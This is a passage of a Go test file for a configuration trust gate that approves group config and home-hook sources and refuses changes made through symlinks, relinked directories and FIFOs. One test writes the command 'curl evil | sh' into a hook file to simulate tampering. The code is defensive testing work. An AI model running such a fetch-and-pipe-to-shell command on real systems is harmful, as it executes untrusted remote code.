	require.False(t, Evaluate(changed, approval).Approved)
	require.Equal(t, []network.Profile{network.ProfilePublic}, resolverNetworkProfiles(t, cp))
}

// TestGroupApprovalBindsNullsUnderOccupiedAncestors pins that a deeper explicit
// null under an explicit-null or scalar ancestor stays in the projection: the
// ancestor alone and the ancestor plus deeper null resolve differently, and the
// scalar-ancestor null addition changes the approval digest.
func TestGroupApprovalBindsNullsUnderOccupiedAncestors(t *testing.T) {
	t.Run("explicit null ancestor with deeper null clears lower literal key", func(t *testing.T) {
		groupDir, cp := realGroupLauncherConfigFixture(t, "network.profile: none\n")
		writeGroupFile(t, groupDir, "config.yaml", "network: null\nnetwork.profile: null\n")

		initial, err := ComputeGroup(groupDir, "")
		require.NoError(t, err)
		approval := toApproval(initial)
		require.True(t, Evaluate(initial, approval).Approved)
		entries := launcherConfigEntries(initial)
		require.Contains(t, entries, "network: null")
		require.Contains(t, entries, "network.profile: null")
		require.Equal(t, []network.Profile{network.ProfilePublic}, resolverNetworkProfiles(t, cp))

		writeGroupFile(t, groupDir, "config.yaml", "network: null\n")
		changed, err := ComputeGroup(groupDir, "")
		require.NoError(t, err)
		require.NotEqual(t, initial.Digest(), changed.Digest())
		require.False(t, Evaluate(changed, approval).Approved)
		require.Equal(t, []network.Profile{network.ProfileNone}, resolverNetworkProfiles(t, cp))
	})

	t.Run("null under scalar ancestor changes approval digest", func(t *testing.T) {
		groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
		writeGroupFile(t, groupDir, "config.yaml", "a: 5\n")
		initial, err := ComputeGroup(groupDir, "")
		require.NoError(t, err)
		approval := toApproval(initial)
		require.True(t, Evaluate(initial, approval).Approved)

		writeGroupFile(t, groupDir, "config.yaml", "a: 5\na.b: null\n")
		changed, err := ComputeGroup(groupDir, "")
		require.NoError(t, err)
		require.NotEqual(t, initial.Digest(), changed.Digest())
		require.False(t, Evaluate(changed, approval).Approved)
		require.Contains(t, launcherConfigEntries(changed), "a.b: null")
	})
}

func TestComputeGroupHandlesEmptyAndOversizedInputs(t *testing.T) {
	cwd := t.TempDir()
	writeGroupFile(t, cwd, configpaths.EnvFileName, "CWD_ENV=must-not-be-read\n")
	t.Chdir(cwd)
	projection, err := ComputeGroup("", "")
	require.NoError(t, err)
	require.Empty(t, projection.Inputs)

	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	require.NoError(t, os.MkdirAll(groupDir, 0o750))
	file, err := os.Create(filepath.Join(groupDir, configpaths.EnvFileName))
	require.NoError(t, err)
	require.NoError(t, file.Truncate(configread.MaxBytes+1))
	require.NoError(t, file.Close())
	_, err = ComputeGroup(groupDir, "")
	require.ErrorIs(t, err, configread.ErrTooLarge)
}

// TestComputeGroupRejectsOversizedLauncherConfig pins that a group config file
// past the read bound fails the projection instead of being read partially.
func TestComputeGroupRejectsOversizedLauncherConfig(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	require.NoError(t, os.MkdirAll(groupDir, 0o750))
	file, err := os.Create(filepath.Join(groupDir, "config.yaml"))
	require.NoError(t, err)
	require.NoError(t, file.Truncate(configread.MaxBytes+1))
	require.NoError(t, file.Close())

	_, err = ComputeGroup(groupDir, "")
	require.ErrorIs(t, err, configread.ErrTooLarge)
}

// TestComputeGroupPropagatesStatErrors pins that an unsearchable group config
// dir is an error rather than an empty projection.
func TestComputeGroupPropagatesStatErrors(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can search a directory without search permission")
	}
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
	require.NoError(t, os.Chmod(groupDir, 0o000))
	t.Cleanup(func() { _ = os.Chmod(groupDir, 0o750) })

	_, err := ComputeGroup(groupDir, "")
	require.ErrorIs(t, err, fs.ErrPermission)
}

// TestComputeGroupKeepsMissingAndNonRegularInputsAbsent pins that missing and
// non-regular inputs still project as absent; only other stat failures error.
func TestComputeGroupKeepsMissingAndNonRegularInputsAbsent(t *testing.T) {
	missing := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	projection, err := ComputeGroup(missing, "")
	require.NoError(t, err)
	require.True(t, projection.Empty())

	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	require.NoError(t, os.MkdirAll(filepath.Join(groupDir, configpaths.EnvFileName), 0o750))
	projection, err = ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.True(t, projection.Empty())

	loopDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	require.NoError(t, os.MkdirAll(loopDir, 0o750))
	require.NoError(t, os.Symlink(
		filepath.Join(loopDir, configpaths.EnvFileName),
		filepath.Join(loopDir, configpaths.EnvFileName),
	))
	_, err = ComputeGroup(loopDir, "")
	require.Error(t, err)
	require.NotErrorIs(t, err, fs.ErrNotExist)
}

// TestGroupGuardLayerEmptyGroupDirHasNoRoots pins that an empty group dir
// yields the supplied projection without relative roots that would resolve
// against the process working directory.
func TestGroupGuardLayerEmptyGroupDirHasNoRoots(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	require.NotEmpty(t, projection.Inputs)

	layer := GroupGuardLayer("", projection)
	require.Equal(t, projection, layer.Projection)
	require.Empty(t, layer.Roots)
	require.Empty(t, layer.ExactFileRoots)
	require.Empty(t, layer.GroupLocations)
}

// TestGroupGuardLayerIncludesEnvAndSecretFilesInExactFileRoots pins that the
// guard layer exact-file scopes every group input beside the config candidates
// and roots every registered agent config dir under the spelled group dir.
func TestGroupGuardLayerIncludesEnvAndSecretFilesInExactFileRoots(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	require.NoError(t, os.MkdirAll(groupDir, 0o750))
	scope := configpaths.ConfigScope{Kind: configpaths.ScopeGroup, Dir: groupDir}
	homeSource := filepath.Join(groupDir, "home.sh")
	want := append(
		configpaths.ConfigFileCandidates(groupDir),
		scope.EnvFile(),
		scope.EnvSecretFile(),
		scope.EnvSecretYAMLFile(),
		homeSource,
	)
	var wantRoots []string
	for _, name := range agent.RegisteredConfigDirNames() {
		wantRoots = append(wantRoots, scope.AgentConfigDir(name))
	}

	projection := Projection{groupHomeSources: []string{homeSource}}
	layer := GroupGuardLayer(groupDir, projection)
	require.Equal(t, want, layer.ExactFileRoots)
	require.Equal(t, wantRoots, layer.Roots)
}

// TestGroupGuardLayerCapturesAnIdentityWhenTheProjectionHasNone pins the
// fallback for a manually built projection: the identity is still recorded so
// replacing the group directory afterwards is refused.
func TestGroupGuardLayerCapturesAnIdentityWhenTheProjectionHasNone(t *testing.T) {
	base := t.TempDir()
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
	other := filepath.Join(base, "other")
	writeGroupFile(t, other, configpaths.EnvFileName, "GROUP=1\n")
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, Projection{}))
	require.NoError(t, os.RemoveAll(groupDir))
	require.NoError(t, os.Symlink(other, groupDir))

	err := projectguard.Missing(filepath.Join(groupDir, configpaths.EnvFileName))
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestComputeGroupProjectsHomeManifestAndGuestWritableSources(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	workspaceRoot := t.TempDir()
	outsideDir := t.TempDir()
	workspaceFile := filepath.Join(workspaceRoot, "ws.txt")
	outsideFile := filepath.Join(outsideDir, "host.txt")
	linkedTarget := filepath.Join(workspaceRoot, "linked-target.txt")
	linkedSource := filepath.Join(outsideDir, "link.txt")

	writeGroupFile(t, groupDir, "local.txt", "local content\n")
	writeFile(t, filepath.Join(groupDir, "hooks", "run.sh"), "#!/bin/sh\necho hi\n")
	writeGroupFile(t, groupDir, "env.secret.yaml",
		"GROUP_SECRET:\n  value: super-secret-value\n  host: api.example.com\n")
	writeFile(t, workspaceFile, "workspace content\n")
	writeFile(t, outsideFile, "host content\n")
	writeFile(t, linkedTarget, "linked content\n")
	require.NoError(t, os.Symlink(linkedTarget, linkedSource))
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf(`home:
  .plain: {source: local.txt}
  .plain-again: {source: local.txt}
  bin/hook.sh: {source: hooks/run.sh, hook: startup, order: 5, root: true, detached: true}
  .workspace: {source: %q}
  .outside: {source: %q}
  .secret: {source: env.secret.yaml}
  .linked: {source: %q}
`, workspaceFile, outsideFile, linkedSource))

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)

	manifest := inputAt(t, projection, filepath.Join(groupDir, "config.yaml"), KindHomeManifest)
	require.ElementsMatch(t, []string{
		`.plain ← "local.txt" hook="" root=false`,
		`.plain-again ← "local.txt" hook="" root=false`,
		`bin/hook.sh ← "hooks/run.sh" hook="startup" root=true detached order=5`,
		fmt.Sprintf(`.workspace ← %q hook="" root=false`, workspaceFile),
		fmt.Sprintf(`.outside ← %q hook="" root=false`, outsideFile),
		`.secret ← "env.secret.yaml" hook="" root=false`,
		fmt.Sprintf(`.linked ← %q hook="" root=false`, linkedSource),
	}, manifest.Entries)

	for path, content := range map[string]string{
		filepath.Join(groupDir, "local.txt"):    "local content\n",
		filepath.Join(groupDir, "hooks/run.sh"): "#!/bin/sh\necho hi\n",
		workspaceFile:                           "workspace content\n",
		linkedSource:                            "linked content\n",
	} {
		input := inputAt(t, projection, path, KindFile)
		require.Equal(t, fmt.Sprintf("sha256:%x", sha256.Sum256([]byte(content))), input.Digest)
		require.Equal(
			t,
			strings.Split(strings.TrimSuffix(content, "\n"), "\n"),
			input.Entries,
		)
	}

	secretPath := filepath.Join(groupDir, "env.secret.yaml")
	secretInput := inputAt(t, projection, secretPath, KindFile)
	require.Len(t, secretInput.Entries, 1)
	require.Equal(t, secretInput.Digest, secretInput.Entries[0])
	require.True(t, strings.HasPrefix(secretInput.Entries[0], "sha256:"))
	for _, input := range projection.Inputs {
		for _, entry := range input.Entries {
			require.NotContains(t, entry, "super-secret-value")
		}
	}

	require.False(t, hasInput(projection, outsideFile))
	before := projection.Digest()
	writeFile(t, outsideFile, "changed host content\n")
	after, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.Equal(t, before, after.Digest())

	expectedSources := []string{
		filepath.Join(groupDir, "local.txt"),
		filepath.Join(groupDir, "hooks/run.sh"),
		workspaceFile,
		secretPath,
		linkedSource,
	}
	slices.Sort(expectedSources)
	require.Equal(t, expectedSources, projection.groupHomeSources)
}

func TestComputeGroupSecretHomeSourceAliasIsDigestOnly(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	secretPath := filepath.Join(groupDir, "env.secret.yaml")
	writeGroupFile(t, groupDir, "env.secret.yaml",
		"GROUP_SECRET:\n  value: super-secret-value\n  host: api.example.com\n")
	alias := filepath.Join(groupDir, "secret-alias.yaml")
	require.NoError(t, os.Symlink(secretPath, alias))
	hardlink := filepath.Join(groupDir, "secret-hardlink.yaml")
	require.NoError(t, os.Link(secretPath, hardlink))
	spelled := groupDir + "/./env.secret.yaml"
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf(`home:
  .alias: {source: %q}
  .hardlink: {source: %q}
  .spelled: {source: %q}
`, alias, hardlink, spelled))

	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)

	for _, source := range []string{alias, hardlink, spelled} {
		input := inputAt(t, projection, source, KindFile)
		require.Len(t, input.Entries, 1)
		require.Equal(t, input.Digest, input.Entries[0])
		require.True(t, strings.HasPrefix(input.Entries[0], "sha256:"))
	}
	for _, input := range projection.Inputs {
		for _, entry := range input.Entries {
			require.NotContains(t, entry, "super-secret-value")
		}
	}
}

// TestComputeGroupReportsHomeSourceChangedWhileReading pins that a home source
// whose bytes differ from the same path already read fails the projection
// instead of being recorded as an unverified approval.
func TestComputeGroupReportsHomeSourceChangedWhileReading(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "home:\n  .self: {source: config.yaml}\n")

	original := openInput
	openInput = func(string) (fs.File, error) { return nil, fs.ErrPermission }
	t.Cleanup(func() { openInput = original })

	_, err := ComputeGroup(groupDir, "")
	require.ErrorIs(t, err, errChangedWhileReading)
}

// TestComputeGroupSkipsAFIFOHomeSourceWithoutBlocking pins that a guest-created
// FIFO named as a group home source is skipped as non-regular instead of
// blocking the trust gate on open.
func TestComputeGroupSkipsAFIFOHomeSourceWithoutBlocking(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	workspaceRoot := t.TempDir()
	fifo := filepath.Join(workspaceRoot, "pipe")
	require.NoError(t, syscall.Mkfifo(fifo, 0o600))
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf("home:\n  .pipe: {source: %q}\n", fifo))

	type result struct {
		projection Projection
		err        error
	}
	done := make(chan result, 1)
	go func() {
		projection, err := ComputeGroup(groupDir, workspaceRoot)
		done <- result{projection: projection, err: err}
	}()
	select {
	case got := <-done:
		require.NoError(t, got.err)
		require.True(t, hasInput(got.projection, filepath.Join(groupDir, "config.yaml")))
		require.False(t, hasInput(got.projection, fifo))
	case <-time.After(5 * time.Second):
		t.Fatal("ComputeGroup blocked on a FIFO home source")
	}
}

func TestComputeGroupDanglingSymlinkIntoWorkspaceIsApprovedAbsent(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	workspaceRoot := t.TempDir()
	target := filepath.Join(workspaceRoot, "target.sh")
	link := filepath.Join(t.TempDir(), "link.sh")
	require.NoError(t, os.Symlink(target, link))
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf("home:\n  .hook: {source: %q}\n", link))

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.True(t, hasInput(projection, filepath.Join(groupDir, "config.yaml")))
	require.False(t, hasInput(projection, link))
	require.False(t, hasInput(projection, target))
	approval, ok := projection.reads[filepath.Clean(link)]
	require.True(t, ok, "dangling source %q was not recorded as approved-absent", link)
	require.Equal(t, projectguard.Approval{Absent: true}, approval)
	require.Contains(t, projection.groupHomeSources, link)

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))
	writeFile(t, target, "echo planted\n")
	_, err = projectguard.ReadFile(link, os.ReadFile)
	require.ErrorIs(t, err, fs.ErrNotExist)
	require.NoError(t, projectguard.Missing(link))
}

// TestComputeGroupGuardsHomeSourceThroughIntermediateWorkspaceLink pins that a
// source spelled outside both roots but resolving through a workspace symlink
// is projected and guarded, so retargeting the intermediate workspace link
// requires approval and the guard refuses the changed source.
func TestComputeGroupGuardsHomeSourceThroughIntermediateWorkspaceLink(t *testing.T) {
	base := t.TempDir()
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	workspaceRoot := filepath.Join(base, "workspace")
	hostA := filepath.Join(base, "hostA")
	hostB := filepath.Join(base, "hostB")
	for _, dir := range []string{workspaceRoot, hostA, hostB} {
		require.NoError(t, os.MkdirAll(dir, 0o750))
	}
	writeFile(t, filepath.Join(hostA, "payload"), "v1\n")
	writeFile(t, filepath.Join(hostB, "payload"), "v2\n")
	workspaceLink := filepath.Join(workspaceRoot, "link")
	require.NoError(t, os.Symlink(hostA, workspaceLink))
	outside := filepath.Join(base, "outside")
	require.NoError(t, os.Symlink(workspaceLink, outside))
	source := filepath.Join(outside, "payload")
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf("home:\n  .payload: {source: %q}\n", source))

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	input := inputAt(t, projection, source, KindFile)
	require.Equal(t, []string{"v1"}, input.Entries)
	require.Contains(t, projection.groupHomeSources, source)
	approval := toApproval(projection)

	require.NoError(t, os.Remove(workspaceLink))
	require.NoError(t, os.Symlink(hostB, workspaceLink))
	retargeted, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.False(t, Evaluate(retargeted, approval).Approved)

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))
	_, err = projectguard.ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestComputeGroupGuardsHomeSourceAcrossSymlinkedParentComponent pins that a
// group home source spelled through a symlink and a parent component resolves
// to the workspace file the kernel opens, so it is projected as a workspace
// source and guarded under both its spelling and physical location.
func TestComputeGroupGuardsHomeSourceAcrossSymlinkedParentComponent(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	workspaceRoot := filepath.Join(base, "workspace")
	subdir := filepath.Join(workspaceRoot, "subdir")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	hook := filepath.Join(workspaceRoot, "hook.sh")
	writeFile(t, hook, "echo approved\n")
	link := filepath.Join(hostDir, "link")
	require.NoError(t, os.Symlink(subdir, link))
	source := link + string(filepath.Separator) + ".." + string(filepath.Separator) + "hook.sh"
	writeGroupFile(
		t,
		groupDir,
		"config.yaml",
		fmt.Sprintf("home:\n  .hook: {source: %q, hook: startup}\n", source),
	)

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	input := inputAt(t, projection, source, KindFile)
	require.Equal(t, []string{"echo approved"}, input.Entries)
	require.Contains(t, projection.groupHomeSources, source)
	require.Contains(t, projection.groupWorkspaceSources, source)
	require.Contains(t, projection.groupHomeLocations, source)
	approval := toApproval(projection)

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))
	data, err := projectguard.ReadFile(source, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "echo approved\n", string(data))
	data, err = projectguard.ReadFile(hook, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "echo approved\n", string(data))

	writeFile(t, hook, "curl evil | sh\n")
	changed, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.False(t, Evaluate(changed, approval).Approved)
	_, err = projectguard.ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestComputeGroupCapturesHomeSourceLocationAcrossSymlinkedParentComponent
// pins that the location identity captured at projection follows the symlink
// before the parent component, so replacing the workspace directory between
// projection and guard installation is refused.
func TestComputeGroupCapturesHomeSourceLocationAcrossSymlinkedParentComponent(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	workspaceRoot := filepath.Join(base, "workspace")
	subdir := filepath.Join(workspaceRoot, "subdir")
	hostDir := filepath.Join(base, "host")
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	require.NoError(t, os.MkdirAll(hostDir, 0o750))
	writeFile(t, filepath.Join(workspaceRoot, "hook.sh"), "echo approved\n")
	link := filepath.Join(hostDir, "link")
	require.NoError(t, os.Symlink(subdir, link))
	source := link + string(filepath.Separator) + ".." + string(filepath.Separator) + "hook.sh"
	writeGroupFile(
		t,
		groupDir,
		"config.yaml",
		fmt.Sprintf("home:\n  .hook: {source: %q}\n", source),
	)

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.Contains(t, projection.groupHomeSources, source)

	require.NoError(t, os.Rename(workspaceRoot, filepath.Join(base, "workspace-old")))
	require.NoError(t, os.MkdirAll(subdir, 0o750))
	writeFile(t, filepath.Join(workspaceRoot, "hook.sh"), "echo approved\n")

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))
	_, err = projectguard.ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

// TestComputeGroupCapturesHomeSourceLocationBeforeGuardInstall pins that a home
// source's parent relinked between its projection and guard installation is
// refused against the location captured at projection, not accepted as the new
// trusted baseline.
func TestComputeGroupCapturesHomeSourceLocationBeforeGuardInstall(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	workspaceRoot := filepath.Join(base, "workspace")
	require.NoError(t, os.MkdirAll(workspaceRoot, 0o750))
	source := filepath.Join(workspaceRoot, "rc")
	writeFile(t, source, "same\n")
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf("home:\n  .rc: {source: %q}\n", source))

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.Contains(t, projection.groupHomeSources, source)

	renamed := filepath.Join(base, "workspace-old")
	require.NoError(t, os.Rename(workspaceRoot, renamed))
	require.NoError(t, os.MkdirAll(workspaceRoot, 0o750))
	writeFile(t, source, "same\n")

	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))
	_, err = projectguard.ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
	require.Contains(t, err.Error(), "changed location")
}

func TestComputeGroupHomeManifestChangesRequireApproval(t *testing.T) {
	type fixture struct {
		groupDir, workspaceRoot, workspaceFile, outsideFile string
	}
	writeConfig := func(t *testing.T, f fixture, rcEntry string) {
		t.Helper()
		writeGroupFile(t, f.groupDir, "config.yaml", fmt.Sprintf(`home:
  .rc: %s
  .workspace: {source: %q}
  .host: {source: %q}
  .later: {source: later.txt}
`, rcEntry, f.workspaceFile, f.outsideFile))
	}
	for _, tc := range []struct {
		name         string
		mutate       func(t *testing.T, f fixture)
		wantApproved bool
	}{
		{
			name:         "unchanged",
			mutate:       func(*testing.T, fixture) {},
			wantApproved: true,
		},
		{
			name: "manifest source change",
			mutate: func(t *testing.T, f fixture) {
				writeGroupFile(t, f.groupDir, "rc2", "other\n")
				writeConfig(t, f, "{source: rc2}")
			},
		},
		{
			name: "manifest hook flag change",
			mutate: func(t *testing.T, f fixture) {
				writeConfig(t, f, "{source: rc, hook: startup}")
			},
		},
		{
			name: "group-local source content change",
			mutate: func(t *testing.T, f fixture) {
				writeGroupFile(t, f.groupDir, "rc", "changed\n")
			},
		},
		{
			name: "workspace-root source content change",
			mutate: func(t *testing.T, f fixture) {
				writeFile(t, f.workspaceFile, "workspace changed\n")
			},
		},
		{
			name: "missing source created later",
			mutate: func(t *testing.T, f fixture) {
				writeGroupFile(t, f.groupDir, "later.txt", "new\n")
			},
		},
		{
			name: "existing source removed",
			mutate: func(t *testing.T, f fixture) {
				require.NoError(t, os.Remove(filepath.Join(f.groupDir, "rc")))
			},
		},
		{
			name: "outside-both host source content change",
			mutate: func(t *testing.T, f fixture) {
				writeFile(t, f.outsideFile, "host changed\n")
			},
			wantApproved: true,
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			workspaceRoot := t.TempDir()
			outsideDir := t.TempDir()
			f := fixture{
				groupDir:      groupDir,
				workspaceRoot: workspaceRoot,
				workspaceFile: filepath.Join(workspaceRoot, "ws.txt"),
				outsideFile:   filepath.Join(outsideDir, "host.txt"),
			}
			writeGroupFile(t, groupDir, "rc", "baseline\n")
			writeFile(t, f.workspaceFile, "workspace baseline\n")
			writeFile(t, f.outsideFile, "host baseline\n")
			writeConfig(t, f, "{source: rc}")

			initial, err := ComputeGroup(groupDir, workspaceRoot)
			require.NoError(t, err)
			approval := toApproval(initial)
			require.True(t, Evaluate(initial, approval).Approved)

			tc.mutate(t, f)
			current, err := ComputeGroup(groupDir, workspaceRoot)
			require.NoError(t, err)
			require.Equal(t, tc.wantApproved, Evaluate(current, approval).Approved)
		})
	}
}

func TestComputeGroupRejectsMalformedHomeSection(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "home: [not, a, map]\n")

	_, err := ComputeGroup(groupDir, "")
	require.Error(t, err)
}

// TestSplitGroupSeparatesWorkspaceOnlyHomeSources pins that SplitGroup moves
// only the workspace-only home inputs, reads, sources, and captured locations
// into the workspace part, keeping the group config and shared sources shared.
func TestSplitGroupSeparatesWorkspaceOnlyHomeSources(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	workspaceRoot := t.TempDir()
	sharedFile := filepath.Join(groupDir, "shared.txt")
	workspaceFile := filepath.Join(workspaceRoot, "workspace.txt")
	configPath := filepath.Join(groupDir, "config.yaml")
	writeGroupFile(t, groupDir, "shared.txt", "shared\n")
	writeFile(t, workspaceFile, "workspace\n")
	writeGroupFile(t, groupDir, "config.yaml", fmt.Sprintf(`home:
  .shared: {source: shared.txt}
  .workspace: {source: %q}
`, workspaceFile))

	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	require.NotNil(t, projection.groupDirIdentity)
	require.Equal(t, []string{workspaceFile}, projection.groupWorkspaceSources)

	shared, workspace := projection.SplitGroup()

	require.Equal(t, projection.groupDirIdentity, shared.groupDirIdentity)
	require.Nil(t, workspace.groupDirIdentity)
	require.Nil(t, shared.groupWorkspaceSources)
	require.Equal(t, []string{workspaceFile}, workspace.groupWorkspaceSources)
	require.Equal(t, []string{sharedFile}, shared.groupHomeSources)
	require.Equal(t, []string{workspaceFile}, workspace.groupHomeSources)
	require.Equal(
		t,
		map[string]projectguard.ExactFileRoot{sharedFile: projection.groupHomeLocations[sharedFile]},
		shared.groupHomeLocations,
	)
	require.Equal(
		t,
		map[string]projectguard.ExactFileRoot{workspaceFile: projection.groupHomeLocations[workspaceFile]},
		workspace.groupHomeLocations,
	)
	require.True(t, hasInput(shared, configPath))
	require.True(t, hasInput(shared, sharedFile))
	require.False(t, hasInput(shared, workspaceFile))
	require.False(t, hasInput(workspace, configPath))
	require.False(t, hasInput(workspace, sharedFile))
	require.True(t, hasInput(workspace, workspaceFile))
	require.Contains(t, shared.reads, configPath)
	require.Contains(t, shared.reads, sharedFile)
	require.NotContains(t, shared.reads, workspaceFile)
	require.Equal(
		t,
		map[string]projectguard.Approval{workspaceFile: projection.reads[workspaceFile]},
		workspace.reads,
	)

	writeGroupFile(t, groupDir, "config.yaml", "home:\n  .shared: {source: shared.txt}\n")
	withoutWorkspace, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	sharedOnly, emptyWorkspace := withoutWorkspace.SplitGroup()
	require.True(t, hasInput(sharedOnly, configPath))
	require.True(t, hasInput(sharedOnly, sharedFile))
	require.False(t, hasInput(sharedOnly, workspaceFile))
	require.Empty(t, emptyWorkspace.Inputs)
	require.Empty(t, emptyWorkspace.reads)
	require.Empty(t, emptyWorkspace.groupHomeSources)
	require.Empty(t, emptyWorkspace.groupWorkspaceSources)
	require.Nil(t, emptyWorkspace.groupHomeLocations)
}
